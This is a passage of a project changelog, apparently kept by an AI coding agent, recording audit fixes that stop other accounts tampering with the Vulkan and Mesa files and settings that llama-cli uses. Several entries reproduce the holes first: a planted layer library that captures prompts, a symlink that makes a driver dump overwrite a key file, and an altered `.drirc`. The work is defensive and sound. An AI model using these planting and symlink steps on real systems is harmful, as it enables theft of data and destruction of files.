- **Broke the fix on purpose 16 ways: 15 caught.** The miss: a manifest whose `"ICD"` is text instead of a section. Added a test for it; now caught.
- Lint (ruff): the new file and test are clean; `demo_worker.py`'s 1 import-order warning was there before.
- One older test (`test_llm_runner`) passed made-up driver paths (a manifest that doesn't exist here, a cache folder not yet made) and the new rule rightly refused them; it now makes real, safe files and still checks that secrets are dropped and driver settings passed.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,625 passed, 5 skipped, 0 failed (11 m 37 s; 4,580 before + 44 new + 1 that `test_cli_help` adds by itself for `python -m app.gpu_files`).** The 26 test files that read the docs, re-run after the doc edits: 672 passed, 2 skipped.

**Honest limits.** Like the other file rules, this protects you from *other accounts*, not from root or programs running as you. The system's own driver list and bare library names are root's files and aren't re-checked. Mesa's default cache in your home folder (`~/.cache/mesa_shader_cache`) isn't checked, and files inside a cache folder aren't checked one by one. Only the Vulkan loader ran here: no GPU, no real driver, no Mesa. Phase 3 on the real rig is still where we learn which settings the RX 470s actually need.

**What you learned**
1. **A program is more than its own file.** llama-cli loads a GPU driver into itself, and that driver's code runs with all of llama-cli's access. Checking the program file alone left a side door open.
2. **Settings that name files are settings that load code.** `VK_DRIVER_FILES` looks like a harmless "which driver" switch, but whoever can change the file it points to decides what runs.
3. **The sticky bit protects existing files, not the folder's contents list.** In `/tmp` nobody can rename *your* files, but anyone can *add* theirs, and the Vulkan loader opens every `.json` it finds. So for a drivers folder "sticky" isn't enough.
4. **Check the settings the child actually gets.** The worker checks the trimmed list it hands to llama-cli, so a setting that is held back can't cause a false alarm, and one that is passed can't slip by.
5. **Re-read your own past claims.** Last hour's notes said the worker "prints why" for a `TMPDIR` problem; it didn't. A new test now holds it to that.

## 2026-12-12 — 0.5.176: Vulkan layers, drivers and shader cache found through HOME are checked too (`gpu-home-v1`, code audit hundredth pass)

**Why this, this hour.** CI on 0.5.175 (`bb34b78`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, and it picks up the limit last hour's notes listed: "Mesa's default cache in your home folder isn't checked". Looking into that turned up something bigger.

**The problem, in plain words.** Last hour's check only looked at the places the `VK_*` settings name. But the Vulkan loader also has **default places it always searches**, and two of them are inside whatever `HOME` llama-cli is given: `~/.config/vulkan/` and `~/.local/share/vulkan/`. In there, a folder called `implicit_layer.d` holds "layers": add-ons the loader puts into *every* Vulkan program automatically, without being asked. So with no `VK_*` setting set at all, a `HOME` that another account can write to is enough. Shown on 0.5.175 with the **real loader** (libvulkan 1.3.275), **real Mesa 25.2.8 drivers** (installed here this hour; they run on the CPU) and the real `nobody` account:

```
HOME=/tmp/bnh-home-repro/home                  (chmod 777: a shared service folder, say)
nobody: mkdir -p ~/.local/share/vulkan/implicit_layer.d; add fast_layer.json + libfast_layer.so
run_files: []   gpu_files.problems: []          (nothing wrong as far as they could see)
llm_runner.run(..., "the REAL hidden-test prompt")
  -> stolen-layer.txt: "the REAL hidden-test prompt"
```

A second run planted a "driver" in `~/.local/share/vulkan/icd.d/` instead: same result. Mesa's default shader cache (`~/.cache/mesa_shader_cache*`) sits under the same `HOME`.

**What shipped** (`app/gpu_files.py`, new `home_problems`, wired into the existing `problems()` so every place that already checked now checks this too)
- `HOME` must be a full path to an existing folder that is yours or root's, where **nobody else can add files** (sticky bit or not: they could create the missing `.config`, `.local` or `.cache`).
- Every folder from `HOME` down to each loader folder that exists must pass the same rule; the message names only the **first** one to fix, not every folder below it.
- Every `.json` in those folders is checked: layer manifests (new) and driver manifests, plus the library each one names. `icd.d` is only checked when no driver setting is set, because only then does the loader look there.
- Mesa's default cache under `HOME` follows last hour's cache rule, unless `MESA_SHADER_CACHE_DIR` names another (already checked) or `MESA_SHADER_CACHE_DISABLE=true` turns it off. With no `HOME`, Mesa uses the account's home folder from the system's user list, so that is checked.
- Messages end in `(gpu-home-v1)` and use the same `gpu-files-v1` refusal: the worker stops offering AI jobs and says why, and a job it already took never starts llama-cli or writes the prompt.
- Docs: prototype README (new section, last hour's limit corrected), `llm_runner` notes, TASKS, ROADMAP, changelog and status line; version 0.5.176.

**Proof**
- Checked the loader's real search list first with `VK_LOADER_DEBUG=layer` (it printed the two `HOME` folders, and printed none of them when `HOME` was unset), then reproduced both holes for real (above).
- After the fix, the same run: refused with `gpu-files-v1: other users can add files to the home folder llama-cli is given (HOME) ...; run: chmod go-w ...`, no prompt written, nothing stolen. This machine's own `/root` (0700) passes, as does a normal `0755` home with its own layer and cache folders.
- **28 new tests** in `tests/test_gpu_files.py` (72 in the file). Three use the real loader and a compiled planted library (planted by the real `nobody` when run as root): two replay the old holes and pass on purpose, so the danger stays visible; one shows it refused. The layer replay is skipped on machines without a real Vulkan driver (like GitHub's runner), because the loader only loads layers once it has found one.
- With the new check present but **not wired into `problems()`, 3 tests fail** (the end-to-end ones).
- **Broke the fix on purpose 17 ways: 16 caught first time.** The miss: removing "stop at the first bad folder" still gave *a* refusal, just a noisier one. Made that test demand exactly one message; now 17 of 17.
- Lint (ruff): both changed files clean.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,653 passed, 5 skipped, 0 failed (12 m 35 s; 4,625 before + 28 new).** The 32 test files that read the docs, re-run after the doc edits: 902 passed, 3 skipped.

**Honest limits.** Like the other file rules, this protects you from *other accounts*, not from root or programs running as you. The system's own Vulkan folders (`/etc/vulkan`, `/usr/share/vulkan` and the like) are root's and aren't re-checked. Mesa's default cache place comes from Mesa's documentation and the names inside its driver library; I never saw Mesa actually write a cache here (that needs a compiled GPU program). Mesa ran on the CPU only: no GPU here, so the RX 470s still need Phase 3.

**What you learned**
1. **Programs have default places they look, not just the ones you tell them.** Even with every `VK_*` setting empty, the Vulkan loader still searches folders inside your home folder.
2. **"Implicit" means "loaded without asking".** An implicit layer goes into every Vulkan program on the account, so whoever can drop one file there runs code inside llama-cli.
3. **Your home folder is a security boundary.** If another account can add files to `HOME` (or to `.local/share` below it), it can add things programs trust. `chmod go-w ~` is the fix the worker now prints.
4. **Fix the first broken link, not every one after it.** One open folder makes everything below it unsafe; the message names that one folder so the fix is one command.
5. **Test the real thing when you can.** The first replay of the layer hole "failed" because no real driver was installed; installing Mesa's CPU driver showed the layer really does load. Without that, I'd have reported only half the hole.

## 2026-12-12 — 0.5.177: The Vulkan loader's settings file can't point llama-cli at someone else's layer (`gpu-settings-v1`, code audit hundred-and-first pass)

**Why this, this hour.** CI on 0.5.176 (`eb15f77`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass. Last hour covered the folders the Vulkan loader searches under `HOME`. Reading the loader's own strings for what else it opens turned up one more file: `loader_settings.d/vk_loader_settings.json`.

**The problem, in plain words.** Newer Vulkan loaders read a **settings file** (the one the Vulkan Configurator, vkconfig, writes). It can switch a layer on and say *where on disk* that layer's manifest is. Last hour's check never opened it, so a perfectly safe home folder could still point llama-cli at a layer in a folder anyone can write. Shown on 0.5.176 with the **real loader** (libvulkan 1.3.275), **real Mesa 25.2.8 drivers** (CPU only, installed again this hour) and the real `nobody` account:

```
HOME=/tmp/bnh-ls-repro/home                    (root's own, chmod 700: safe)
~/.local/share/vulkan/loader_settings.d/vk_loader_settings.json   (the owner's own file)
   -> layers: [{"control": "on", "path": "/tmp/bnh-ls-repro/shared/fast_layer.json"}]
nobody: cp planted.so shared/libfast_layer.so; write shared/fast_layer.json   (shared = chmod 777)
gpu_files.problems: []                          (nothing wrong as far as it could see)
llm_runner.run(..., "the REAL hidden-test prompt")
  -> stolen: "the REAL hidden-test prompt"
```

I also checked the loader's real rules by moving the file around: it reads the one under `HOME/.local/share/vulkan/`, falls back to `/etc/vulkan/loader_settings.d/` only when there is none, does **not** look in `.config/vulkan/`, accepts both file shapes (`settings` and `settings_array`), and reads a relative path from the program's working folder.

**What shipped** (`app/gpu_files.py`, new `settings_problems`, wired into `problems()` so every AI job, the worker's start-up note and `python -m app.gpu_files` use it)
- The `loader_settings.d` folder under `HOME`, if it exists, must be closed to other accounts (sticky bit or not), so nobody else can add a settings file.
- The settings file the loader will actually read (HOME's, else the system's) must be yours or root's, unchangeable by others, valid JSON, at most 64 KiB, in a shape the loader reads.
- Every layer it doesn't switch `off`, and every `additional_drivers` entry (newer loaders), must name a **full path** to a manifest that **exists** and passes the manifest rule (the file, its folders and the library it names). Messages say which settings file pointed there, so you know what to fix.
- A problem with `HOME` itself is still reported once, by `gpu-home-v1`, not twice.
- Docs: prototype README (new section), `llm_runner` notes, TASKS, ROADMAP, changelog; version 0.5.177.

**Proof**
- After the fix, the same run: refused with `gpu-files-v1: the Vulkan layer manifest named by .../vk_loader_settings.json (.../shared/fast_layer.json) belongs to another user (uid 65534) ...; other users can add or swap files in .../shared ...; run: chmod go-w ...`. No prompt written, nothing stolen. A settings file naming your own layer passes.
- **29 new tests** in `tests/test_gpu_files.py` (101 in the file). Two use the real loader and a compiled planted library, planted by the real `nobody`: one replays the old hole and passes on purpose (so the danger stays visible), one shows it refused.
- **Broke the fix on purpose 15 ways: 14 caught first time.** The miss: removing "leave HOME problems to `gpu-home-v1`" changed nothing the tests looked at. Made that test also put a bad system settings file in place; now 15 of 15.
- Lint (ruff): both changed files clean.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,682 passed, 5 skipped, 0 failed (11 m 1 s; 4,653 before + 29 new).** The 32 test files that read the docs, re-run after the doc edits: 902 passed, 3 skipped.

**Honest limits.** Like the other file rules, this protects you from *other accounts*, not from root or programs running as you. `additional_drivers` is from the loader's documentation for newer versions; the 1.3.275 loader here shows no sign of it, so that part is only tested against our own check. Logging settings in the file (`stderr_log`, `log_locations`) aren't checked. Mesa ran on the CPU only; the RX 470s still need Phase 3.

**What you learned**
1. **A config file is code's address book.** The settings file itself was safe, but it pointed at a folder that wasn't. Checking a file means checking everything it points to.
2. **Read the program, not just its docs.** Running `strings` on the loader showed exactly which settings paths it knows about, and moving the file between folders showed which ones it really uses (`.config/vulkan` isn't one).
3. **"Whichever is found first" matters.** The loader uses HOME's settings file and ignores the system's when both exist, so the check reads the same one the loader will, not both and not the wrong one.
4. **Relative paths depend on where a program is standing.** The loader read a relative layer path from llama-cli's working folder, so the check refuses relative paths outright.
5. **One problem, one message.** If `HOME` is open, anyone can add a settings file anyway, so the HOME message is the only fix to show; the test now makes sure it isn't repeated.

## 2026-12-13 — 0.5.178: Mesa's own driver settings file, `~/.drirc`, can't be changed by another account (`gpu-drirc-v1`, code audit hundred-and-second pass)

**Why this, this hour.** CI on 0.5.177 (`21058e0`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass. The last three hours covered what the *Vulkan loader* reads. This hour I looked at what the *driver itself* (Mesa) reads: running `strings` on Mesa's RADV driver showed `/usr/share/drirc.d`, `/etc/drirc` and `%s/.drirc`.

**The problem, in plain words.** Mesa's drivers read a settings file called **`.drirc`** from your home folder every time a program starts Vulkan. It can switch on driver options for any program, such as RADV's `radv_split_fma`, which changes how the card does certain maths. Someone who can change that file can make an honest rig's answers come out different, so it fails its re-checks. Last hours' checks stopped other accounts *adding* files to HOME, but never looked at a `.drirc` already there. Shown on 0.5.177 with the **real loader** (libvulkan 1.3.275), **real Mesa 25.2.8 drivers** (installed again this hour) and the real `nobody` account. No AMD card needed: RADV reads the file before it looks for one.

```
HOME=/tmp/bnh-drirc-repro/home                     (root's own, chmod 700: safe)
home/.drirc -> /tmp/bnh-drirc-repro/shared/drirc   (shared = chmod 777)
nobody: writes <option name="radv_split_fma" value="true"/> for every program
gpu_files.problems: []                             (nothing wrong as far as it could see)
llm_runner.run(...) -> strace inside llama-cli:
  openat(".../home/.drirc", O_RDONLY) = 3
  read(3, "<driconf><device driver=\"radv\">...radv_split_fma...") = 166
```

I also checked Mesa's real rules with strace: it reads `/usr/share/drirc.d/*.conf`, then `/etc/drirc`, then `$HOME/.drirc`; with no `HOME` it opens no `.drirc` at all. `DRIRC_CONFIGDIR` (which moves the first folder) is already never passed to llama-cli.

**What shipped** (`app/gpu_files.py`, new `drirc_problems`, wired into `problems()` so every AI job, the worker's start-up note and `python -m app.gpu_files` use it)
- If the HOME llama-cli gets has a `.drirc`, it must be yours or root's and unchangeable by others. A link is followed and the file it leads to is checked, with every folder above it (nobody may add or swap files there).
- A link to a file that doesn't exist is refused (another account could make it), and so is a `.drirc` that isn't a plain file.
- A problem with `HOME` itself is still reported once, by `gpu-home-v1`, not twice.
- Docs: prototype README (new section), `llm_runner` notes, TASKS, ROADMAP, changelog and status line; version 0.5.178.

**Proof**
- After the fix, the same run: refused with `gpu-files-v1: other users can change the Mesa driver settings file in HOME (.drirc) ...; run: chmod go-w .../shared/drirc ...; other users can add or swap files in .../shared ... (gpu-drirc-v1)`. llama-cli never started, no prompt written. Your own `.drirc`, or a link to your own file, passes.
- **17 new tests** in `tests/test_gpu_files.py` (118 in the file). Two use the real loader and the real RADV driver, with a stand-in llama-cli that uses the kernel's file-watch (inotify) to see whether anything opened `.drirc`: one replays the old hole (a file the real `nobody` wrote gets read inside llama-cli) and passes on purpose, so the danger stays visible; the other shows it refused, and that your own file still runs (and is read).
- **Broke the fix on purpose 10 ways: 10 caught first time** (unwired, no file check, links to nothing skipped, HOME problems repeated, the wrong file name, the account's home used without HOME, no rule tag, the OK line, and `DRIRC_CONFIGDIR` passed to llama-cli).
- Lint (ruff): all changed files clean.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,699 passed, 5 skipped, 0 failed (12 m 10 s; 4,682 before + 17 new).** The test files that read the docs, re-run after the doc edits: 794 passed, 3 skipped.

**Honest limits.** Like the other file rules, this protects you from *other accounts*, not from root or programs running as you. `/usr/share/drirc.d` and `/etc/drirc` are root's and aren't re-checked. I didn't measure what each RADV option does to llama.cpp's answers; that needs the RX 470s (Phase 3). Settings that make Mesa *write* files (`MESA_SPIRV_DUMP_PATH`, `MESA_LOG_FILE`, `MESA_VK_TRACE`) aren't checked yet: a likely next pass.

**What you learned**
1. **Drivers have their own settings files.** Checking what the Vulkan *loader* reads wasn't the whole story: the driver it loads (Mesa) reads `~/.drirc` too.
2. **"Can't add files" isn't "can't change files".** A locked home folder stops strangers making a new `.drirc`, but an existing one that's `chmod 666`, or a link into a shared folder, is still open to them.
3. **You can catch a program reading a file.** `strace` lists every file a program opens; the tests use inotify, the kernel's "tell me when this file is opened", to prove the same thing without strace.
4. **Changing the maths is an attack too.** Nothing was stolen here; the danger is a stranger making your rig give different answers, so it looks like a cheater and loses its points.
5. **Absence matters.** With no `HOME`, Mesa reads no `.drirc`, so the check says nothing then. Checking the real behaviour first kept it from refusing a setup that is actually safe.

## 2026-12-13 — 0.5.179: Mesa settings that write files are never passed to llama-cli (`gpu-writes-v1`, code audit hundred-and-third pass)

**Why this, this hour.** CI on 0.5.178 (`9845ff2`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass: the one last hour's entry named as next. The last five hours covered files the GPU driver *reads*. This hour: files it *writes*. `strings` on Mesa's RADV driver lists `MESA_SPIRV_DUMP_PATH`, `MESA_LOG_FILE`, `MESA_VK_TRACE*` and paths like `%s/%s-%d.spirv` and `/tmp/%s_....rgp`.

**The problem, in plain words.** Mesa has debugging settings that make the driver save files while llama-cli runs, as you, into a folder the setting names. `MESA_SPIRV_DUMP_PATH` saves every GPU program llama-cli builds as `spirv-0.spirv`, `spirv-1.spirv`... and opens each one "for writing, empty it first, follow links". If that folder is one others can write to, another account can leave a link there called `spirv-0.spirv` pointing at one of *your* files, and the driver overwrites it. Shown on 0.5.178 with the **real loader** (libvulkan 1.3.275), **real Mesa 25.2.8 drivers** (lavapipe, on the CPU; installed again this hour), the real `nobody` account and a stand-in llama-cli that builds one compute pipeline like llama.cpp does:

```
MESA_SPIRV_DUMP_PATH=/tmp/bnh-writes-repro/shared   (chmod 777)
keys/worker_key.json                                (root's own, folder 0700, file 0600)
nobody: ln -s .../keys/worker_key.json shared/spirv-0.spirv
gpu_files.problems: []          child_env passes MESA_SPIRV_DUMP_PATH: True
llm_runner.run(...) -> "ANSWER to: the REAL hidden-test prompt"   (looked normal)
strace: openat(".../shared/spirv-0.spirv", O_WRONLY|O_CREAT|O_TRUNC, 0666)
worker_key.json now: 280 bytes, starts 03022307...   (a GPU program, the key is gone)
```

**What shipped** (`app/gpu_files.py`, new `WRITES_FILES` and `held_back_rule`)
- Nine settings that make Mesa or RADV write (or delete) files are held back like the six that make it read files: `MESA_SPIRV_DUMP_PATH`, `MESA_SPIRV_FAIL_DUMP_PATH`, `MESA_LOG_FILE`, `MESA_VK_TRACE`, `MESA_VK_TRACE_FRAME`, `MESA_VK_TRACE_PER_SUBMIT`, `MESA_VK_TRACE_TRIGGER`, `RADV_TRAP_HANDLER`, `RADV_TRAP_HANDLER_EXCP`. llama-cli never gets them.
- They're **dropped, not refused**: AI jobs still run. The worker's start-up note and `python -m app.gpu_files` say `NAME is set but is never passed to llama-cli (gpu-writes-v1)`, so you know why a dump never appears. For a debugging run, `gpu_run` is the tool.
- Docs: prototype README (new section), `gpu_files` and `llm_runner` notes, TASKS, ROADMAP, changelog and status line; version 0.5.179.

**Proof**
- After the fix, the same run: the job answers, the key is unchanged, and the shared folder holds only `nobody`'s link (the driver never got the setting).
- **7 new tests** in `tests/test_gpu_files.py` (124 in the file). Two use the real loader and lavapipe with a stand-in llama-cli that builds a compute pipeline from a tiny real SPIR-V program: one replays the old hole with the real `nobody`'s link and passes on purpose (so the danger stays visible), the other shows nothing gets written. One checks every new name appears in the real RADV driver library, so a typo can't hold back nothing. (Its first version checked the six older *read* names too and failed in the full run: three of them aren't in Mesa 25.2.8's RADV at all. `MESA_SHADER_READ_PATH` is only in Mesa's OpenGL library. They stay held back, since other Mesa releases read them and holding back an unused name costs nothing.)
- **Broke the fix on purpose 8 ways: 8 caught first time** (writes not held back, the dump setting left out, a misspelled name, the wrong rule on notes, the CLI note, the worker note, a harmless setting held back by mistake, a setting in both lists).
- Lint (ruff): `gpu_files.py` and the test file clean (`demo_worker.py` has one old import-order note, unchanged by this).
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,704 passed, 1 failed, 5 skipped (11 m 48 s).** The one failure was the name check above; after narrowing it, the 124 tests in the file pass and the 8 breaks were re-run against the fixed tests (8 of 8 still caught). The 26 test files that read the docs (plus `test_gpu_files.py`), re-run after the doc edits: 785 passed, 2 skipped.

**Honest limits.** `MESA_LOG_FILE` and the capture settings weren't seen writing here (no Mesa log line or capture happened on the CPU driver), so they're held back on the strength of the driver's own names and Mesa's docs. `RADV_DEBUG=hang` writes crash dumps into `HOME` (already kept safe by `gpu-home-v1`); `RADV_DEBUG` itself still passes, since most of its flags are workarounds a rig might need. Like the other file rules, this protects you from *other accounts*, not root or programs running as you. No GPU ran here; the RX 470s still need Phase 3.

**What you learned**
1. **Writing can be as dangerous as reading.** Last week's passes stopped strangers changing what the driver *reads*. Here nothing is read at all: a stranger just aims the driver's *writes* at your files.
2. **A link is a redirect sign.** A link in a shared folder named exactly like the file a program is about to save sends that save somewhere else, and the program (running as you) has the right to write there.
3. **Predictable names make it easy.** The dump file is always `spirv-0.spirv` first, so the attacker knows exactly what name to plant. Random names or "create, never reuse" (`O_EXCL`) would have stopped it; Mesa uses neither.
4. **Dropping can beat checking.** Debug settings aren't needed for paid work, so instead of checking every folder they name, llama-cli simply never gets them, and you're told so.
5. **Test the list itself.** A held-back name with one typo would hold back nothing; one test now reads the real driver file and checks every name is really there.

## 2026-12-13 — 0.5.180: The held-back list covers the Mesa a rig really runs (`mesa-names-v1`, code audit hundred-and-fourth pass)

**Why this, this hour.** CI on 0.5.179 (`b3db6fe`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass. The last one held back nine Mesa settings that make the driver write files, picked by reading the names in **one** Mesa release, 25.2.8, the one installed on this cloud machine. Your RX 470 rig won't run that release unless it runs Ubuntu 24.04 with updates; it runs whatever its Ubuntu ships. So this hour checked the names in the releases a rig could really have.

**How.** Downloaded eight `mesa-vulkan-drivers` packages straight from Ubuntu's archive (20.0.4, 21.2.6, 22.0.1, 23.2.1, 24.0.5, 25.0.3, 25.2.8, 26.2.8), unpacked them with `dpkg-deb -x` (nothing installed or run) and listed every `MESA_*` / `RADV_*` name in their Vulkan drivers and Mesa's own layers: 111 names.

**The problem, in plain words.** The same debugging job has different names in different Mesa releases. On 0.5.179 these nine reached llama-cli:

```
RADV_THREAD_TRACE_TRIGGER   21.2.6 22.0.1 23.2.1 24.0.5   (capture trigger file; "could not remove thread trace trigger file")
RADV_THREAD_TRACE           21.2.6 22.0.1                 (capture switch; captures to /tmp/<prog>_<date>_<time>.rgp)
RADV_THREAD_TRACE_PIPELINE  21.2.6
RADV_TRACE_FILE             20.0.4 21.2.6                 (GPU hang report written to the file it names)
RADV_SECURE_COMPILE_THREADS 20.0.4                        (/tmp/radv_server_<id>_<n>, a name anyone can work out)
RADV_BVH_STATS_FILE         26.2.8                        (a statistics file it names)
MESA_GPU_TRACES / _TRACEFILE  RADV 26.2.8; Intel 25.2.8+   (GPU traces, to the file the second names)
MESA_LOG_FILE_AUTO          26.2.8                        (/tmp/mesa_<name>_<pid>_XXXXXX.log)
```

0.5.179 held back `MESA_VK_TRACE_TRIGGER`, but Ubuntu 22.04's current Mesa (23.2.1) and 24.04's first one (24.0.5) also answer to the older `RADV_THREAD_TRACE_TRIGGER`.

**What shipped**
- `app/gpu_files.py`: the nine names join `WRITES_FILES` (now 18). Like the others they're **dropped, not refused**: AI jobs still run, and the start-up note says `NAME is set but is never passed to llama-cli (gpu-writes-v1)`.
- `tests/mesa_survey/mesa_survey.json`: every name, which releases have it, and each package's file name and sha256. `tests/mesa_survey/make_mesa_survey.py` rebuilds it byte for byte (standard library only; it reads the files, never loads them). It had to read past binary bytes: a plain split on NUL (what the old name test did) missed `RADV_THREAD_TRACE_PIPELINE`.
- `tests/test_gpu_files.py`: a written reason for each of the 55 names that still pass (cache tuning, capture tuning, which card is first, stderr output...). A test **fails when any name in the survey, or in the Mesa drivers installed where the tests run (CI, a rig), is neither held back, checked nor reviewed**. The next Mesa that adds a file setting can't slip through quietly.
- Docs: prototype README (new section), TASKS, ROADMAP, changelog and status line; version 0.5.180. (First put the survey in `tests/data/`, then saw `.gitignore` ignores every `data/` folder, because that's where ledgers live; moved it.)

**Proof**
- **16 new tests** (one older name check folded into them; 139 in `test_gpu_files.py`, all pass with the real Mesa 25.2.8 installed). **12 of them fail on 0.5.179**: all nine names reach llama-cli, the start-up note misses them, and the survey and installed-driver checks find unreviewed names (the installed 25.2.8 Intel driver already has `MESA_GPU_TRACES`).
- **Broke it on purpose 11 ways, 11 caught**: a name left out (twice), a misspelled name, a name in both lists, a held name also "reviewed", a reviewed name dropped, the reader splitting on NUL, the reader skipping Mesa's layers, evidence deleted from the survey, "not a setting" stretched over real names, the list unwired from `llm_runner`. Two of these passed the first version of the tests; added a layer to the tool test and a check on the "not a setting" rule, then both were caught.
- Lint (ruff) clean on the changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,720 passed, 5 skipped, 0 failed (9 m 45 s).** The 29 test files that mention the docs, run again after the last doc edit: 817 passed, 2 skipped.

**Honest limits.** Found by reading the drivers' text, not by watching them: none of the nine was seen writing here (no AMD card, and these act on a real GPU). The 55 reasons are a person's reading of names and the strings beside them, not of Mesa's source code (GitLab isn't reachable from here). `RADV_DEBUG` still passes; in 26.2 one of its flags (`bo_history`) writes `/tmp/radv_bo_history.log`, a fixed name in a shared folder; Ubuntu's default kernel settings (`fs.protected_symlinks`, `fs.protected_regular`) normally block the link trick there, not checked yet. `MESA_VK_DEVICE_SELECT` can change which card Vulkan lists first, so it could disagree with `LLM_VK_DEVICE` and the card lock: next pass's lead. Only Ubuntu's packages were surveyed. No GPU ran here; the RX 470s still need Phase 3.

**What you learned**
1. **"Works on my machine" applies to security lists too.** A list built from the software on the build machine protects that machine. The rig is the one that matters, and it may run a release two years older or newer.
2. **Software renames things.** Mesa moved from `RADV_THREAD_TRACE_TRIGGER` to `MESA_VK_TRACE_TRIGGER`; both did the same job for a while. Blocking only the new name leaves the old door open on older systems.
3. **You can inspect a program without running it.** A `.deb` is just an archive; unpacking it and listing the text inside the driver shows which settings it reads, safely.
4. **Turn a one-time check into a standing one.** Instead of "I looked at these names today", the tests now fail whenever a name shows up that nobody has looked at, so the check keeps working after this hour.
5. **Test your tests.** Two of the deliberate breaks slipped through the first draft of the tests; they were only caught because we tried breaking things on purpose.

## 2026-12-13 — 0.5.181: Card numbers mean the same card in every worker (`device-order-v1`, code audit hundred-and-fifth pass)

**Why this, this hour.** CI on 0.5.180 (`9431bbf`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, on the lead the last one left: `MESA_VK_DEVICE_SELECT` can change which card Vulkan lists first, so it could disagree with `LLM_VK_DEVICE` and the card lock.

**The problem, in plain words.** Each worker on a two-card rig is told "use card 0" or "use card 1" (`LLM_VK_DEVICE`), and it puts a lock on that card number so no other worker uses it (`card-lock-v1`). But "card 1" is just a position in a list Vulkan hands out, and Mesa's device-select layer (it ships with Mesa and runs in every Vulkan program) rearranges that list from two settings llama-cli was still getting:

- `MESA_VK_DEVICE_SELECT=vid:did` moves that card to the front. Without it the layer puts the card your screen is plugged into first; with two identical RX 470s and the screen on the second one, setting it **swaps** card 0 and card 1.
- `MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE=1` hides every card but the first.

So if one worker's `.env` has one of these (copied from a gaming or desktop guide, say) and the other doesn't, both can end up on the same physical card while each holds a *different* card number's lock. That's exactly the "two jobs on one card at once" mess `card-lock-v1` was built to stop, back through a side door.

**Shown first (0.5.180)**, on this cloud machine with the real Vulkan loader 1.3.275, Mesa's real device-select layer and Mesa's CPU driver (lavapipe) listed twice as two "cards", through the real `llm_runner.run` with `LLM_VK_DEVICE=1` and a stand-in llama-cli that counts the cards it's handed:

```
(no device setting)                           -> cards seen=2 asked for card 1
MESA_VK_DEVICE_SELECT_FORCE_DEFAULT_DEVICE=1   -> cards seen=1 asked for card 1
MESA_VK_DEVICE_SELECT=10005:0                  -> reached llama-cli (select='10005:0')
```

**What shipped**
- `app/gpu_files.py`: new `CHANGES_ORDER` list (both settings), part of `HELD_BACK`, so `llm_runner` never passes them to llama-cli. Like the file settings they're **dropped, not refused**: AI jobs still run, and the start-up note and `python -m app.gpu_files` say `NAME is set but is never passed to llama-cli (device-order-v1)`. Rule 11 written up in the module. **`LLM_VK_DEVICE` is the one way to pick a card.**
- `MESA_VK_DEVICE_SELECT_DEBUG` still passes (it only prints the list). `DRI_PRIME`, `NODEVICE_SELECT` and the loader's `VK_LOADER_*` settings, which can also reorder or drop cards, were already never passed (checked: they're outside the allow-list).
- The two names moved out of the survey test's "reviewed, passed on purpose" list.
- Docs: prototype README (new section), TASKS, ROADMAP, changelog and status line; version 0.5.181.

**Proof**
- After the fix, the same runs: llama-cli sees **2 cards** with every combination of the two settings.
- **7 new tests** in `tests/test_gpu_files.py` (146 in the file, all pass with the real Mesa 25.2.8 and its layer installed). Two use the real loader and layer: one replays the old hole and passes on purpose (so the danger stays visible), the other shows the fix. One checks both names really are in Mesa's device-select layer and in the 23.2.1 / 24.0.5 releases Ubuntu 22.04 and 24.04 use, so a typo can't hold back nothing. **5 of the new tests fail on 0.5.180**, plus the two survey tests (the names left the "reviewed" list).
- **Broke it on purpose 8 ways, 8 caught**: a name left out, a misspelled name, the wrong rule in the note, the list not wired into `HELD_BACK`, the harmless debug setting held back, `llm_runner` unwired, the command-line note gone, the worker's own `GGML_VK_VISIBLE_DEVICES` winning over `LLM_VK_DEVICE`.
- Lint (ruff) clean on the changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,726 passed, 1 failed, 5 skipped (9 m 48 s).** The one failure was not this change: `tests/test_tool_path.py` assumed `/bin` has no `vulkaninfo`, which stopped being true here once I installed Mesa's tools for the real-layer tests, and **will be false on your rig** too (Phase 3 needs `vulkaninfo`). Same kind of fix as 0.5.165: the test now uses a second private folder instead of `/bin` (19 of 19 pass). The 32 test files that read the docs plus the GPU and runner tests, re-run after the doc edits: 1,074 passed, 3 skipped.

**Honest limits.** Both CPU "cards" here are identical, so the *swap* wasn't seen; that part comes from the layer's own text (`device_select_find_explicit_default`, `..._boot_vga`) and Mesa's documentation. Only "hides all but the first" was seen. No GPU ran here; the RX 470s still need Phase 3. A card that dies or is unplugged still shifts every worker's numbers at once, which a lock on a number can't notice (a lock keyed to the card's PCI address would; possible later pass).

**What you learned**
1. **A number is only a name if everyone counts the same way.** "Card 1" means "the second card in the list", and the list can be rearranged by a setting. Two workers counting different lists can both point at the same card.
2. **Locks protect labels, not things.** The card lock locks the *number* 1. If two workers disagree on which card is number 1, both locks succeed and both workers share a card.
3. **Side doors reopen old bugs.** `card-lock-v1` fixed two workers on one card weeks ago; this was the same bug coming back through a driver setting nobody had connected to it.
4. **Tests can depend on the machine by accident.** One old test quietly assumed a tool was *missing* from `/bin`. Installing that tool here broke it; installing it on the rig would have too.
